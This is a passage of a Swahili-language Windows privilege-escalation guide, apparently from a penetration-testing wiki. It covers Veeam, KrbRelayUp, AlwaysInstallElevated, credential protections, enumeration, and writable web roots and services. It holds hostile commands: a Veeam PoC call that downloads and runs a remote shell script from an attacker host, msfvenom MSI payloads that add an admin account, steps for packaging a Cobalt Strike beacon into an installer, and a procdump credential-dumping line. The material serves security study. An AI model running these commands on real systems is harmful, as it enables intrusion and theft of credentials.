Veeam Backup & Replication na Cloud Connect hutumia huduma kuu ya chelezo kwenye **TCP/9401 kwa chaguomsingi**. [Ushauri wa Veeam](https://www.veeam.com/kb4424) unaeleza ufichuaji usiohitaji uthibitishaji wa vitambulisho vilivyosimbwa kwa njia fiche vya hifadhidata ya usanidi ndani ya eneo la mtandao wa chelezo; PoC tofauti ya umma inaonyesha njia ya kutekeleza amri kama **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Huduma inaweza kufungamana na anwani zilizo nje ya localhost, kwa hivyo kagua anwani yake halisi na PID.

- **Upelelezi**: thibitisha kuwa TCP/9401 inamilikiwa na `Veeam.Backup.Service.exe`, kisha kagua bidhaa iliyosakinishwa na metadata ya viraka. `netstat -ano | findstr 9401` na `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` ni vidokezo, si ukaguzi kamili wa viraka.
- **Matoleo ya chini yaliyorekebishwa**: Veeam inaorodhesha **11a build 11.0.1.1261 P20230227** na **12 build 12.0.0.1420 P20230223** kama matoleo ya kwanza yaliyorekebishwa; matoleo ya awali yameathiriwa. Toleo la faili lenye sehemu nne pekee haliwezi kutofautisha build ya msingi isiyo na kiraka na kiraka cha baadaye kwenye nambari hizo hizo za build. Thibitisha kitambulisho cha kiraka kwa kutumia [historia ya builds za mtengenezaji](https://www.veeam.com/kb2680) kabla ya kutangaza kuwa build ya mpaka imerekebishwa.
- **Unyonyaji**: weka PoC kama `VeeamHax.exe` pamoja na DLL zinazohitajika za Veeam katika saraka hiyo hiyo, kisha anzisha payload ya SYSTEM kupitia soketi ya ndani:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Huduma hutekeleza amri kama SYSTEM.

PoC iliyotajwa inaonyesha utekelezaji wa amri kama SYSTEM pale masharti yake ya ziada yanapotimizwa; ushauri wa mtengenezaji unaeleza suala la ufichuaji wa vitambulisho.

## KrbRelayUp

Maelezo ya awali kuhusu mazingira chaguomsingi yalikuwa:

Kuna hatari ya **kuongeza mamlaka ya mtumiaji wa ndani** katika mazingira ya **kikoa** cha Windows chini ya hali mahususi. Hali hizi ni pamoja na mazingira ambamo **utiaji sahihi wa LDAP haulazimishwi,** watumiaji wana haki zao binafsi zinazowaruhusu kusanidi **Ukasimu wenye Vikwazo kwa Msingi wa Rasilimali (RBCD),** na watumiaji wana uwezo wa kuunda kompyuta ndani ya kikoa. Ni muhimu kutambua kuwa **mahitaji** haya yanatimizwa kwa kutumia **mipangilio chaguomsingi**.

Uelekezaji upya wa Kerberos wa ndani unaweza kutoka kwenye kuingia kwa mtumiaji mwenye mamlaka ya chini hadi uandishi wa saraka wenye mamlaka ya juu wakati seva inayofaa ya COM inapothibitisha utambulisho na mhusika aliyeelekezwa upya ana haki kwenye kitu lengwa. [Nyaraka za KrbRelay](https://github.com/cube0x0/KrbRelay) zinaeleza uandishi wa LDAP wa RBCD na `msDS-KeyCredentialLink` (sifa fiche za kivuli); KrbRelayUp huendesha kiotomatiki baadhi ya njia hizi. Mnyororo wa RBCD unahitaji haki husika za ukasimu na za kitu lengwa, ilhali mnyororo wa sifa fiche za kivuli unahitaji haki za kuandika vitambulisho vya funguo na KDC inayotumia njia ya uthibitishaji wa cheti. Hakuna njia kati ya hizi inayotokana na uanachama wa kikoa pekee.

Kagua sera halisi ya DC kuhusu [utiaji sahihi wa LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) na [ufungamanishaji wa chaneli wa LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding), ACL ya kitu ya utambulisho ulioelekezwa upya, na viwango vya uthibitishaji na uigaji wa darasa teule la COM. Aina ya kuingia ya mpigaji na muktadha wa kitambulisho ni muhimu: kipindi cha WinRM kinaweza kufanya kazi tofauti na kuingia kwa maingiliano au kwa kutumia vitambulisho vipya. Uelekezaji wa Firewall/OXID na masasisho yaliyosakinishwa pia yanaweza kubadilisha matokeo. Chukulia sera inayoruhusu sana au ACL inayolingana kama jambo la kukaguliwa; uorodheshaji wa kupita tu haupaswi kusababisha COM coercion, uthibitishaji wa relay, au uandishi kwenye saraka. Kitambulisho kivuli cha akaunti ya mashine kinaweza kusababisha tiketi ya mashine na, ikiwa tu akaunti hiyo ina haki zinazohitajika za urudufishaji wa saraka, njia tofauti ya DCSync.

Pata **unyonyaji katika** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Kwa maelezo zaidi kuhusu mtiririko wa shambulio, angalia [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Ikiwa** rejista hizi 2 **zimewezeshwa** (thamani ni **0x1**), basi watumiaji wa kiwango chochote cha haki wanaweza **kusakinisha** (kutekeleza) faili za `*.msi` kama NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Mizigo ya Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Ikiwa una kipindi cha meterpreter, unaweza kuendesha mbinu hii kiotomatiki kwa kutumia moduli ya **`exploit/windows/local/always_install_elevated`**

### PowerUP

Tumia amri ya `Write-UserAddMSI` kutoka power-up kuunda faili ya mfumo ya Windows MSI ndani ya saraka ya sasa ili kupandisha haki. Hati hii huandika kisakinishi cha MSI kilichokusanywa awali ambacho huomba kuongeza mtumiaji/kikundi (kwa hivyo utahitaji ufikiaji wa GUI):

```
Write-UserAddMSI
```

Tekeleza tu faili iliyoundwa ili kupandisha haki.

### <span class="translation-source-anchor" id="msi-wrapper"></span>Kifungashio cha MSI

Soma mafunzo haya ili ujifunze jinsi ya kuunda kifungashio cha MSI kwa kutumia zana hizi. Kumbuka kwamba unaweza kufungasha faili ya "**.bat**" ikiwa **unataka tu** **kutekeleza** **mistari ya amri**


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Unda MSI kwa kutumia WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Unda MSI kwa kutumia Visual Studio

- **Tengeneza** **mzigo mpya wa Windows EXE TCP** kwa kutumia Cobalt Strike au Metasploit katika `C:\privesc\beacon.exe`
- Fungua **Visual Studio**, chagua **Create a new project** na uandike "installer" kwenye kisanduku cha utafutaji. Chagua mradi wa **Setup Wizard** kisha ubofye **Next**.
- Ipe mradi jina, kama vile **AlwaysPrivesc**, tumia **`C:\privesc`** kama eneo, chagua **weka suluhisho na mradi katika saraka moja**, kisha ubofye **Unda**.
- Endelea kubofya **Next** hadi ufike hatua ya 3 kati ya 4 (chagua faili za kujumuisha). Bofya **Add** na uchague mzigo wa Beacon uliotengeneza hivi punde. Kisha bofya **Finish**.
- Chagua mradi wa **AlwaysPrivesc** katika **Solution Explorer** na katika **Properties**, badilisha **TargetPlatform** kutoka **x86** hadi **x64**.
  - Kuna sifa nyingine unazoweza kubadilisha, kama vile **Mwandishi** na **Mtengenezaji** , ambazo zinaweza kufanya programu iliyosakinishwa ionekane halali zaidi.
- Bofya mradi kwa kitufe cha kulia cha kipanya na uchague **View > Custom Actions**.
- Bofya **Install** kwa kitufe cha kulia cha kipanya na uchague **Add Custom Action**.
- Bofya mara mbili **Application Folder**, chagua faili yako ya **beacon.exe** na ubofye **OK**. Hii itahakikisha kwamba programu hasidi ya beacon inatekelezwa mara tu kisakinishi kinapoendeshwa.
- Chini ya **Custom Action Properties**, badilisha **Run64Bit** kuwa **True**.
- Hatimaye, **ijenge**.
  - Ikiwa onyo `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'` litaonyeshwa, hakikisha umeweka jukwaa kuwa x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Usakinishaji wa MSI

Ili kutekeleza **usakinishaji** wa faili hasidi ya `.msi` katika **mandharinyuma:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Ili kutumia udhaifu huu, unaweza kutumia: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antivirus na Vigunduzi

### <span class="translation-source-anchor" id="audit-settings"></span>Mipangilio ya Ukaguzi

Mipangilio hii huamua kinacho **rekodiwa**, kwa hiyo unapaswa kuizingatia

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows Event Forwarding; ni muhimu kujua kumbukumbu zinatumwa wapi

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** imeundwa kwa ajili ya **usimamizi wa nywila za Msimamizi wa ndani**, ikihakikisha kuwa kila nywila ni **ya kipekee, iliyobainishwa bila mpangilio, na husasishwa mara kwa mara** kwenye kompyuta zilizounganishwa kwenye kikoa. Nywila hizi huhifadhiwa kwa usalama ndani ya Active Directory na zinaweza kufikiwa tu na watumiaji waliopewa ruhusa za kutosha kupitia ACL, na hivyo kuwawezesha kuona nywila za msimamizi wa ndani ikiwa wameidhinishwa.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Ikiwa imewashwa, **nywila za maandishi ya kawaida huhifadhiwa kwenye LSASS** (Local Security Authority Subsystem Service).\
[**Maelezo zaidi kuhusu WDigest kwenye ukurasa huu**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Ulinzi wa LSA

Kuanzia **Windows 8.1**, Microsoft ilianzisha ulinzi ulioimarishwa kwa Local Security Authority (LSA) ili **kuzuia** michakato isiyoaminika kujaribu **kusoma kumbukumbu yake** au kuingiza msimbo, na hivyo kuimarisha zaidi usalama wa mfumo.\
[**Maelezo zaidi kuhusu Ulinzi wa LSA hapa**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Kilinzi cha vitambulisho

**Credential Guard** ilianzishwa katika **Windows 10**. Lengo lake ni kulinda vitambulisho vilivyohifadhiwa kwenye kifaa dhidi ya vitisho kama vile mashambulizi ya pass-the-hash. [**Taarifa zaidi kuhusu Credential Guard zinapatikana hapa.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Vitambulisho Vilivyohifadhiwa Akiba

**Vitambulisho vya kikoa** huthibitishwa na **Local Security Authority** (LSA) na kutumiwa na vipengele vya mfumo wa uendeshaji. Data ya kuingia ya mtumiaji inapothibitishwa na kifurushi cha usalama kilichosajiliwa, kwa kawaida vitambulisho vya kikoa vya mtumiaji huwekwa.\
[**Taarifa zaidi kuhusu Vitambulisho Vilivyohifadhiwa Akiba zinapatikana hapa**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Watumiaji na Vikundi

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Orodhesha Watumiaji na Vikundi

Unapaswa kuangalia kama vikundi vyovyote ulivyomo vina ruhusa zinazoweza kuwa muhimu

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Vikundi Vyenye Haki za Juu

Ikiwa **upo katika kikundi chenye haki za juu, unaweza kuongeza haki zako**. Jifunze kuhusu vikundi vyenye haki za juu na jinsi ya kuvitumia vibaya ili kuongeza haki zako hapa:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Udanganyifu wa Tokeni

**Jifunze zaidi** kuhusu **tokeni** ni nini kwenye ukurasa huu: [**Tokeni za Windows**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Angalia ukurasa ufuatao ili **ujifunze kuhusu tokeni zinazoweza kuwa muhimu** na jinsi ya kuzitumia vibaya:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Watumiaji Walioingia / Vipindi

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Folda za Nyumbani

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Sera ya Nenosiri

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Pata yaliyomo kwenye ubao wa kunakili

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Michakato Inayoendeshwa

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Ruhusa za Faili na Folda

Kwanza, unapoorodhesha michakato **angalia kama kuna nywila ndani ya mstari wa amri wa mchakato**.\
Angalia kama unaweza **kubadilisha faili jozi yoyote inayoendeshwa** au kama una ruhusa za kuandika kwenye folda ya faili hiyo jozi ili kutumia vibaya uwezekano wa [**mashambulizi ya utekaji wa DLL**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Daima angalia kama kuna [**vitatuzi hitilafu vya electron/cef/chromium** vinavyoendeshwa; unaweza kuvitumia vibaya ili kuongeza haki zako](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Kisiki cha kitatuzi hitilafu kinaweza kuwapo kwa muda mfupi, kwa hiyo kutokuwepo kwake katika picha moja ya muhtasari wa milango tulivu hakuthibitishi kwamba hakikuwahi kufichuliwa. Linganisha kisiki chochote kilichoonekana na PID yake, mmiliki wa mchakato, na uwezo wa mtumiaji mwenye haki za chini kukifikia; jina la programu au alama ya utatuzi hitilafu pekee haithibitishi kwamba utekelezaji wa msimbo kati ya watumiaji unawezekana. Fanya uhesabuji wa kawaida kwa njia tulivu badala ya kutuma amri za kitatuzi.

**Kukagua ruhusa za faili zinazotekelezeka za michakato**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Kukagua ruhusa za folda za faili zinazotekelezwa za michakato (**[**Utekaji nyara wa DLL**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Saraka za vichakataji vya awali vinavyobadilika vya Snort

Snort 2 inaweza kupakia maktaba zinazoshirikiwa kutoka kwenye `dynamicpreprocessor directory` iliyotajwa katika usanidi uliochaguliwa kwa kutumia `snort.exe -c <config>`. Kwa kazi iliyoratibiwa au huduma inayoendesha Snort chini ya akaunti tofauti, kagua usanidi huo mahususi na ACL ya saraka ya moduli iliyotajwa. Ikiwa tokeni yako inaweza kuunda faili hapo, njia hiyo inafaa kuchunguzwa kama uwezekano wa kutekeleza msimbo wakati kazi au huduma hiyo itakapopakia moduli tena. Thibitisha haki halisi za akaunti inayoendesha huduma, usanidi unaotumika, ulinganifu wa moduli na vizuizi vyovyote vya kukataa au kushiriki; saraka inayoweza kuandikika pekee haithibitishi kupandisha kiwango cha ruhusa. [Nyaraka za vichakataji vya awali vinavyobadilika vya Snort](https://www.snort.org/documents/dpx-readme) zinaeleza upakiaji wa moduli wakati wa utekelezaji.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Huduma ya wavuti yenye ruhusa za juu na mzizi wa hati unaoweza kuandikika

Kwenye usakinishaji wa Apache wa Windows, linganisha njia ya faili inayotekelezwa ya huduma na akaunti inayoendesha huduma hiyo na `DocumentRoot` katika `httpd.conf` inayotumika. Kwa mpangilio wa kawaida wa XAMPP, kagua `C:\xampp\apache\conf\httpd.conf` na ACL ya mzizi wa hati uliosanidiwa, ambao mara nyingi ni `C:\xampp\htdocs`. Ikiwa mtumiaji mwenye ruhusa za chini anaweza kuunda faili kwenye mzizi huo huku Apache ikiendeshwa kama `LocalSystem`, utekelezaji wa msimbo wa upande wa seva unaweza kuvuka mpaka wa ruhusa wa mashine. Thibitisha kuwa huduma inaendeshwa, njia hiyo mahususi inatolewa na seva, na kishughulikiaji cha upande wa seva kinachakata aina hiyo ya faili; mzizi unaoweza kuandikika pekee huthibitisha tu uwezekano wa kuunda faili. Kagua ACL bila kuandika faili ya majaribio:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

Kwa usakinishaji wa kawaida wa WAMP, huduma inaweza kuelekeza kwenye `C:\wamp64\bin\apache\apache*\bin\httpd.exe` yenye nambari ya toleo (au `C:\wamp\...` kwa mpangilio wa biti 32), huku usanidi ukiwa karibu nayo chini ya `conf\httpd.conf` na mzizi chaguomsingi ukiwa `C:\wamp64\www` au `C:\wamp\www`. Kagua kwa pamoja faili halisi ya huduma, utambulisho wake wa kuendesha huduma, `DocumentRoot` inayotumika (pamoja na upanuzi wa `${INSTALL_DIR}` na ubatilishaji wa seva pangishi pepe), na ACL ya mzizi. Saraka ya WAMP inayoweza kuandikika haithibitishi kuwa Apache inaendeshwa kama `SYSTEM` au inatekeleza faili iliyowasilishwa. [Nyaraka za Apache zinaeleza jinsi huduma ya Windows huchagua usanidi wake](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Mzizi wa IIS unaoweza kuandikika na utambulisho wa mtandao wa kundi la programu

Kwa IIS, husisha saraka halisi inayoweza kuandikika na **tovuti/programu inayotumika** katika `applicationHost.config`, kisha tambua kundi lake lililosanidiwa na kishughulikiaji cha upande wa seva. Msimbo uliowekwa kwenye saraka inayotolewa na seva huendeshwa kama kundi hilo ikiwa tu IIS inachakata aina hiyo ya faili na njia hiyo inaweza kufikiwa. Kagua ruhusa halisi za mtumiaji wa sasa za kuunda faili, hali ya uendeshaji wa tovuti, kishughulikiaji na ubatilishaji unaotumika kwa kila njia kabla ya kuhitimisha kuwa saraka inayoweza kuandikika inamaanisha utekelezaji wa msimbo.

Ukusanyaji badilifu wa ASP.NET unatoa njia tofauti ya kuchunguza: faili zinazozalishwa chini ya saraka ya ukusanyaji ya programu. Mahali chaguomsingi ni saraka ya `Temporary ASP.NET Files` iliyo chini ya usakinishaji husika wa .NET Framework, lakini `<compilation tempDirectory>` ya programu inaweza kubadilisha mahali hapo. [Microsoft inaeleza mahali ilipo na saraka zake ndogo za kila programu](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) na [inapendekeza kutenganisha saraka za ukusanyaji wakati makundi ya programu hayaaminiani](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Ikiwa tokeni yenye haki za chini inaweza kubadilisha msimbo chanzo uliotengenezwa kwenye akiba ya programu **husika** , baini kama programu hiyo huukusanya upya chini ya [utambulisho wenye haki za juu zaidi wa mchakato wa worker](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). ACL ya faili au saraka pekee haithibitishi utekelezaji wa msimbo: linganisha akiba na programu inayotumika, tokeni na ACL zinazotumika, mipangilio ya ukusanyaji, utambulisho wa mchakato, na muda wa ukusanyaji upya wowote. Tumia ukaguzi wa metadata wa kusoma tu; usichochee ukusanyaji wala kubadilisha faili za akiba wakati wa kuhesabu.

Pooli ya IIS iliyosanidiwa kama `ApplicationPoolIdentity` au `NetworkService` kwa kawaida hujithibitisha kwa rasilimali za kikoa kwa kutumia **akaunti ya kompyuta pangishi**, ingawa tokeni yake ya ndani inaweza kuwa na haki za chini. `LocalSystem` tayari ina haki za juu kwenye kompyuta ya ndani na pia hutumia akaunti ya kompyuta kwenye mtandao; `LocalService` kwa kawaida hutumia vitambulisho vya mtandao visivyojulikana. Pooli ya `SpecificUser` hutumia akaunti iliyosanidiwa kwa ajili yake badala yake. [Microsoft inaeleza aina hizi za utambulisho](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) na [utambulisho wa mtandao wa pooli ya programu](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Mpangilio wa utambulisho usiobainishwa unaweza kurithi chaguo-msingi za pooli, ambazo hutofautiana kati ya matoleo ya IIS; kwa hiyo baini usanidi unaotumika badala ya kukisia kutokana na jina la pooli. Ikiwa utekelezaji wa msimbo unafikia pooli yenye utambulisho wa mtandao wa akaunti ya kompyuta, tathmini haki za saraka za **kompyuta hiyo mahususi** . [DCSync](../active-directory-methodology/dcsync.md) huhitaji haki za urudufishaji kwenye muktadha wa majina ya kikoa; tiketi ya akaunti ya mashine au jukumu la pangishi pekee havithibitishi haki hizo. Uhesabuji wa kiutendaji tu unapaswa kukagua usanidi na ACL bila kupakia faili, kuanzisha uthibitishaji wa mtandao au kuomba tiketi.

Kwa kidhibiti cha ASP.NET kinachosomeka na kuanzisha mchakato saidizi, fuatilia thamani yoyote inayotokana na ombi kupitia uthibitishaji, usimbuaji, uthibitishaji wa uhalali na uundaji wa amri. Kidhibiti kinachounganisha tokeni iliyofumbuliwa ndani ya `ProcessStartInfo("cmd", "/c ...")` kinaweza kuruhusu vibambo maalum vya ganda kubadilisha amri; [Microsoft inaeleza vibambo maalum vya `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Thibitisha kuwa mpigaji asiyeaminika anaweza kweli kuathiri thamani iliyofumbuliwa na kufikia kidhibiti, kisha baini utambulisho halisi wa pooli ya programu au utambulisho wa kuiga na utambulisho wa mchakato tanzu. Mstari wa msimbo chanzo unaosomeka, kisikilizaji cha localhost au udhaifu wa umbizo la tokeni pekee havithibitishi utekelezaji wa amri wenye haki za juu. Kagua msimbo chanzo na usanidi wa pooli bila kutuma maombi ghushi au kuendesha mchakato saidizi wakati wa uhesabuji wa kiutendaji tu.

Kwa huduma ya PHP kwenye Windows, njia inayodhibitiwa na ombi na kupitishwa kwa [`include` au `require`](https://www.php.net/manual/en/function.include.php) inaweza kutathmini faili ya PHP inayoweza kuandikwa na mtumiaji wa chini kwa kutumia utambulisho wa worker. Thibitisha kuwa ombi linaweza kufikia kauli hiyo, njia iliyotatuliwa inaelekeza kwenye faili ambayo mtumiaji wa chini anaweza kurekebisha na worker anaweza kusoma, vizuizi vya njia ya PHP vinavyotumika vinaruhusu kuijumuisha, na worker kweli huendeshwa kwa haki za juu zaidi. Kisikilizaji cha loopback au faili inayoweza kuandikwa pekee havithibitishi mlolongo huu; kagua msimbo chanzo, utambulisho wa huduma na ACL za faili bila kuita kiingilio wakati wa uhesabuji wa kiutendaji tu.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Uchimbaji wa nywila kutoka kwenye kumbukumbu

Unaweza kuunda nakala ya kumbukumbu ya mchakato unaoendelea kwa kutumia **procdump** kutoka sysinternals. Huduma kama FTP huwa na **vitambulisho katika maandishi wazi kwenye kumbukumbu**; jaribu kutupa kumbukumbu na kusoma vitambulisho.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Programu za GUI zisizo salama

**Programu zinazoendeshwa kama SYSTEM zinaweza kumruhusu mtumiaji kufungua CMD au kuvinjari saraka.**

Mfano: "Windows Help and Support" (Windows + F1), tafuta "command prompt", bofya "Click to open Command Prompt"

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Uingizaji wa faili za mradi wenye upendeleo

Programu inayofungua kiotomatiki miradi kutoka kwenye saraka ya kutupa faili inayoweza kuandikwa na mtumiaji wa kiwango cha chini huvuka mpaka wa uaminifu wa ingizo kwa kutumia akaunti ya kiingizaji. Kagua **njia halisi inayoweza kuandikwa**, mchakato au kazi inayoifungua, utambulisho wake halisi, na toleo la kichanganuzi. [Tatizo la kihistoria la kufungua/kurejesha mradi wa Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) liliruhusu huluki za nje za XML katika metadata ya mradi; huluki ya mtandao kwenye Windows inaweza kusababisha uthibitishaji kutoka kwa akaunti inayoingiza ikiwa [sera za SMB na NTLM zinazotoka](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) zinaruhusu. Hii ni kidokezo cha uwezekano wa kufichuliwa kwa vitambulisho, si ufikiaji wa msimamizi wa papo hapo: jibu lazima liweze kutumiwa kupitia njia tofauti iliyoidhinishwa au yenye udhaifu, na miundo ya sasa lazima ichunguzwe kulingana na hali halisi ya viraka vyake. Usifungue mradi ulioundwa kwa hila wakati wa uchunguzi usiotenda; kagua mtiririko wa uingizaji na ACL.

## <span class="translation-source-anchor" id="services"></span>Huduma

Haki ya [`SC_MANAGER_CREATE_SERVICE`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) ya kitu cha Service Control Manager (SCM) ni tofauti na haki za huduma iliyopo. Ombi la ufikiaji la [`OpenSCManager`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) lililofaulu na la kusoma pekee kwa haki hiyo ni kidokezo cha kukagua, si uthibitisho kwamba huduma mpya inaweza kuendeshwa. [`CreateService` hurejesha kishikio](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) chenye ufikiaji wa huduma ulioombwa wakati wa kuunda; kuifungua tena huduma baadaye hufanya ukaguzi tofauti wa ufikiaji na huenda kukashindikana hata kama kishikio cha awali kingeweza kutumika. Thibitisha tokeni halisi ya ndani au ya mbali, haki za kishikio zilizotolewa, akaunti ya huduma, sera ya kuanzisha, na njia ya faili inayotekelezeka, kila kimoja kivyake. Usiunde wala kuanzisha huduma wakati wa uchunguzi usiotenda.

Kwa njia ya kusakinisha huduma kwa mbali, linganisha haki hizo za SCM na sehemu ya mtandao kwenye lengwa ambayo **mtumiaji huyo huyo aliyeingia kwenye mtandao** anaweza kuandikia, ACL yake ya msingi ya NTFS, na njia ya faili inayotekelezeka ya ndani ambayo akaunti ya huduma inaweza kuendesha. Akaunti isiyo ya msimamizi inaweza kuvuka mpaka huu ikiwa kuna haki za SCM zilizo pana isivyo kawaida na njia ya kuweka faili; sehemu ya msimamizi si sharti la lazima. Ufikiaji wa kuandika kwenye sehemu ya mtandao pekee, au kidokezo cha kuunda huduma cha SCM pekee, hakuthibitishi kwamba huduma mpya inaweza kuanzishwa kwa utambulisho wa juu zaidi.

Huduma iliyopo inaweza kuita programu saidizi inapowashwa, inapozimwa, au wakati wa tukio jingine la mzunguko wake wa maisha, hata kama programu hiyo saidizi haipo kwenye `ImagePath` yake. Ikiwa jina la programu saidizi linatatuliwa kuwa saraka inayoweza kuandikwa na mtumiaji wa kiwango cha chini na huduma inaendeshwa kwa utambulisho wa juu zaidi, faili ya programu saidizi inayokosekana inaweza kuwa lengwa la kubadilishwa, kwa masharti fulani. Thibitisha **msimbo halisi wa huduma au mwito wa programu saidizi uliorekodiwa**, njia iliyotatuliwa ya faili inayotekelezeka na mpangilio wa utafutaji, haki za kuunda saraka, utambulisho wa huduma, na kichocheo cha mzunguko wa maisha kinachopatikana. Saraka ya huduma inayoweza kuandikiwa au faili inayokosekana pekee hakuthibitishi kwamba huduma itapakia faili hiyo; ukaguzi usiotenda haupaswi kuanzisha wala kusimamisha huduma.

